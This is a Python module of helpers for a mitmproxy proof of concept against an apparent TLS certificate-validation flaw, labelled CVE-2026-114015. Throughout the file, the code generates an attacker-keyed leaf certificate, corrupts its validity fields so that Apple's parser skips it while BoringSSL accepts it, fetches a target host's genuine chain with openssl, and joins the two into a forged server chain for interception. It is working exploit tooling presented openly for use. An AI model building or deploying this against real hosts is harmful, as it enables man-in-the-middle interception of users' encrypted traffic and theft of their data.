"""Certificate/chain helpers for CVE-2026-114015 mitmproxy support.

This module intentionally only uses the Python standard library and the
``openssl`` CLI so it can be unit-tested without importing mitmproxy.

The CVE-2026-114015 trick is:

* ``chain[0]`` is a certificate signed by our local intermediate whose
  validity UTCTime contents are corrupted. BoringSSL's minimal parser only
  needs the SPKI (and thus accepts it), while Apple's
  ``SecCertificateCreateWithBytes`` rejects it and vulnerable 27.3 code skips
  the failed leaf.
* ``chain[1..]`` is the genuine public certificate chain of the target host,
  which is then validated by ``SecTrust`` as the effective leaf.

The TLS handshake is authenticated with the attacker private key matching the
malformed leaf's public key.
"""

from __future__ import annotations

import base64
import ipaddress
import os
import re
import subprocess
import threading
import time
from pathlib import Path

_leaf_lock = threading.Lock()
_HOST_RE = re.compile(r"^[A-Za-z0-9._:-]+$")
_CERT_RE = re.compile(
    r"-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----", re.DOTALL
)


def safe_name(host: str) -> str:
    return re.sub(r"[^A-Za-z0-9._-]", "_", host)


def normalize_host(host: str) -> str:
    return host.strip().lower().rstrip(".")


def sslip_host_for_ip(ip: str) -> str:
    """Return the sslip.io hostname for an IPv4 address.

    Example: ``203.0.113.5`` -> ``203-0-113-5.sslip.io``.
    """
    addr = ipaddress.ip_address(ip.strip())
    if not isinstance(addr, ipaddress.IPv4Address):
        raise ValueError(
            "sslip.io hostname derivation currently supports IPv4 addresses only; "
            "use --cve-connect-ip HOST=IP for arbitrary/IPv6 mappings"
        )
    return str(addr).replace(".", "-") + ".sslip.io"


def der_to_pem(der_bytes: bytes) -> str:
    b64 = base64.b64encode(der_bytes).decode("ascii")
    lines = "\n".join(b64[i : i + 64] for i in range(0, len(b64), 64))
    return "-----BEGIN CERTIFICATE-----\n" + lines + "\n-----END CERTIFICATE-----\n"


def corrupt_validity_times(der: bytes) -> bytes:
    """Corrupt the two UTCTime/GeneralizedTime values in an X.509 certificate.

    The DER structure is preserved (same tag/length), only the time contents
    are replaced with ``X`` bytes. This keeps the certificate loadable by
    OpenSSL/BoringSSL's minimal parser while making
    ``SecCertificateCreateWithBytes`` reject it.
    """
    d = bytearray(der)

    def read_tlv(off: int) -> tuple[int, int, int]:
        if off + 2 > len(d):
            raise ValueError("truncated DER TLV")
        tag = d[off]
        p = off + 1
        length = d[p]
        p += 1
        if length & 0x80:
            n = length & 0x7F
            if n == 0 or n > 4 or p + n > len(d):
                raise ValueError("unsupported DER length")
            length = int.from_bytes(d[p : p + n], "big")
            p += n
        if p + length > len(d):
            raise ValueError("DER TLV exceeds buffer")
        return tag, p, length

    def children(start: int, end: int) -> list[tuple[int, int, int, int]]:
        out: list[tuple[int, int, int, int]] = []
        p = start
        while p < end:
            tag, cstart, length = read_tlv(p)
            out.append((p, tag, cstart, length))
            p = cstart + length
        if p != end:
            raise ValueError("DER children do not align with parent length")
        return out

    tag, p, length = read_tlv(0)
    if tag != 0x30:
        raise ValueError("certificate is not a DER SEQUENCE")
    top = children(p, p + length)
    if not top or top[0][1] != 0x30:
        raise ValueError("missing TBSCertificate")
    _, tbs_tag, tbs_start, tbs_len = top[0]
    if tbs_tag != 0x30:
        raise ValueError("TBSCertificate is not a SEQUENCE")
    kids = children(tbs_start, tbs_start + tbs_len)
    idx = 1 if kids and kids[0][1] == 0xA0 else 0
    if len(kids) <= idx + 3:
        raise ValueError("TBSCertificate has no validity field")
    validity = kids[idx + 3]
    if validity[1] != 0x30:
        raise ValueError("validity is not a SEQUENCE")
    times = children(validity[2], validity[2] + validity[3])
    if len(times) < 2:
        raise ValueError("validity has fewer than two times")
    for _, ttag, cstart, tlen in times[:2]:
        if ttag not in (0x17, 0x18):
            raise ValueError(f"unexpected time tag 0x{ttag:02x}")
        if tlen == 0:
            raise ValueError("zero-length time")
        d[cstart : cstart + tlen] = b"X" * tlen
    return bytes(d)


def _run(cmd: list[str], timeout: float = 20) -> subprocess.CompletedProcess[bytes]:
    try:
        return subprocess.run(
            cmd,
            input=b"",
            capture_output=True,
            timeout=timeout,
            check=True,
        )
    except FileNotFoundError as e:
        raise RuntimeError("openssl executable not found in PATH") from e
    except subprocess.TimeoutExpired as e:
        raise RuntimeError(f"command timed out after {timeout}s: {' '.join(cmd)}") from e
    except subprocess.CalledProcessError as e:
        err = (e.stderr or b"").decode("latin1", "replace")[:400]
        raise RuntimeError(f"command failed ({e.returncode}): {' '.join(cmd)}: {err}") from e


def _atomic_write(path: Path, data: bytes) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_name(f".{path.name}.{os.getpid()}.{threading.get_ident()}.tmp")
    tmp.write_bytes(data)
    os.replace(tmp, path)


def generate_malformed_leaf(
    host: str,
    attacker_key: Path,
    intermediate_cert: Path,
    intermediate_key: Path,
    cache_dir: Path,
    *,
    timeout: float = 20,
) -> Path:
    """Generate (or reuse) the malformed leaf PEM for ``host``.

    The leaf is signed by the local intermediate CA using ``attacker_key`` and
    its validity times are corrupted afterwards. The serial file is kept in the
    cache directory so the parent PoC's ``certs/`` directory is never modified.
    """
    host = normalize_host(host)
    if not host or not _HOST_RE.match(host):
        raise ValueError(f"unsupported host name for leaf generation: {host!r}")
    attacker_key = Path(attacker_key).expanduser()
    intermediate_cert = Path(intermediate_cert).expanduser()
    intermediate_key = Path(intermediate_key).expanduser()
    for label, p in (
        ("attacker key", attacker_key),
        ("intermediate cert", intermediate_cert),
        ("intermediate key", intermediate_key),
    ):
        if not p.is_file():
            raise FileNotFoundError(f"{label} not found: {p}")

    cache = Path(cache_dir).expanduser() / safe_name(host)
    leaf_pem = cache / "malformed_leaf.pem"
    if leaf_pem.is_file():
        return leaf_pem

    with _leaf_lock:
        if leaf_pem.is_file():
            return leaf_pem
        cache.mkdir(parents=True, exist_ok=True)
        csr = cache / "leaf.csr"
        valid_pem = cache / "leaf.pem"
        der = cache / "leaf.der"
        malformed_der = cache / "malformed_leaf.der"
        ext = cache / "leaf.ext"
        serial = cache / "intermediate.srl"

        _run(
            [
                "openssl",
                "req",
                "-new",
                "-key",
                str(attacker_key),
                "-out",
                str(csr),
                "-subj",
                f"/CN={host}",
            ],
            timeout=timeout,
        )
        try:
            ipaddress.ip_address(host)
            is_ip = True
        except ValueError:
            is_ip = False
        san = f"IP:{host}" if is_ip else f"DNS:{host}"
        ext.write_text(
            "basicConstraints=critical,CA:FALSE\n"
            "keyUsage=critical,digitalSignature\n"
            "extendedKeyUsage=serverAuth\n"
            f"subjectAltName={san}\n"
            "subjectKeyIdentifier=hash\n"
            "authorityKeyIdentifier=keyid:always\n",
            encoding="ascii",
        )
        x509_cmd = [
            "openssl",
            "x509",
            "-req",
            "-in",
            str(csr),
            "-CA",
            str(intermediate_cert),
            "-CAkey",
            str(intermediate_key),
            "-CAserial",
            str(serial),
            "-out",
            str(valid_pem),
            "-days",
            "365",
            "-extfile",
            str(ext),
        ]
        if not serial.exists():
            x509_cmd.append("-CAcreateserial")
        _run(x509_cmd, timeout=timeout)
        _run(
            ["openssl", "x509", "-in", str(valid_pem), "-outform", "DER", "-out", str(der)],
            timeout=timeout,
        )
        bad_der = corrupt_validity_times(der.read_bytes())
        _atomic_write(malformed_der, bad_der)
        _atomic_write(leaf_pem, der_to_pem(bad_der).encode("ascii"))
        return leaf_pem


def _connect_arg(host: str, port: int) -> str:
    if ":" in host and not host.startswith("["):
        return f"[{host}]:{port}"
    return f"{host}:{port}"


def fetch_chain_from(
    connect_host: str,
    sni: str,
    *,
    port: int = 443,
    timeout: float = 20,
) -> str:
    """Fetch the PEM certificate chain presented by ``connect_host`` with SNI ``sni``."""
    cmd = [
        "openssl",
        "s_client",
        "-connect",
        _connect_arg(connect_host, port),
        "-showcerts",
    ]
    try:
        ipaddress.ip_address(sni)
    except ValueError:
        cmd += ["-servername", sni]
    out = _run(cmd, timeout=timeout)
    text = out.stdout.decode("latin1", "replace")
    blocks = _CERT_RE.findall(text)
    if not blocks:
        err = (out.stderr or b"").decode("latin1", "replace")[:200]
        raise RuntimeError(
            f"no certificate chain returned by {connect_host}:{port} (SNI={sni}): {err}"
        )
    return "\n".join(blocks) + "\n"


def fetch_genuine_chain(
    host: str,
    *,
    connect_ip: str | None = None,
    chain_source: str | None = None,
    port: int = 443,
    timeout: float = 20,
) -> str:
    """Fetch the genuine public certificate chain for ``host``.

    Candidate order mirrors the reference PoC: an explicit ``chain_source``
    first (using that source as both TCP destination and SNI), then the host
    itself via ``connect_ip`` if given, then the host via normal DNS, then
    parent domains (useful for wildcard certificates).
    """
    host = normalize_host(host)
    candidates: list[tuple[str, str]] = []
    if chain_source:
        source = chain_source.strip()
        candidates.append((source, source))
    if connect_ip:
        candidates.append((host, connect_ip))
    candidates.append((host, host))
    parts = host.split(".")
    for i in range(1, len(parts) - 1):
        parent = ".".join(parts[i:])
        candidates.append((parent, parent))

    seen: set[tuple[str, str]] = set()
    last_err: Exception | None = None
    for sni, connect_host in candidates:
        key = (sni.lower(), connect_host.lower())
        if key in seen:
            continue
        seen.add(key)
        try:
            return fetch_chain_from(connect_host, sni, port=port, timeout=timeout)
        except Exception as e:  # try next candidate
            last_err = e
    raise last_err or RuntimeError(f"could not fetch certificate chain for {host}")


def assemble_chain_file(leaf_pem: Path, genuine_pem: str, chain_file: Path) -> Path:
    """Write ``[malformed leaf] + [genuine chain]`` to ``chain_file`` atomically."""
    leaf = Path(leaf_pem).read_text(encoding="ascii").strip()
    genuine = genuine_pem.strip()
    if not genuine:
        raise ValueError("empty genuine chain")
    data = (leaf + "\n" + genuine + "\n").encode("ascii")
    _atomic_write(Path(chain_file), data)
    return Path(chain_file)


def ensure_chain_file(
    host: str,
    *,
    attacker_key: Path,
    intermediate_cert: Path,
    intermediate_key: Path,
    cache_dir: Path,
    connect_ip: str | None = None,
    chain_source: str | None = None,
    port: int = 443,
    timeout: float = 20,
    refresh: bool = False,
) -> Path:
    """Return a cached chain file containing malformed leaf + genuine chain."""
    host = normalize_host(host)
    cache = Path(cache_dir).expanduser() / safe_name(host)
    chain_file = cache / (
        "server_chain.pem" if port == 443 else f"server_chain_{port}.pem"
    )
    if chain_file.is_file() and not refresh:
        return chain_file
    leaf = generate_malformed_leaf(
        host,
        attacker_key,
        intermediate_cert,
        intermediate_key,
        cache_dir,
        timeout=timeout,
    )
    genuine = fetch_genuine_chain(
        host,
        connect_ip=connect_ip,
        chain_source=chain_source,
        port=port,
        timeout=timeout,
    )
    return assemble_chain_file(leaf, genuine, chain_file)


def timestamp() -> str:
    return time.strftime("%Y-%m-%d %H:%M:%S")
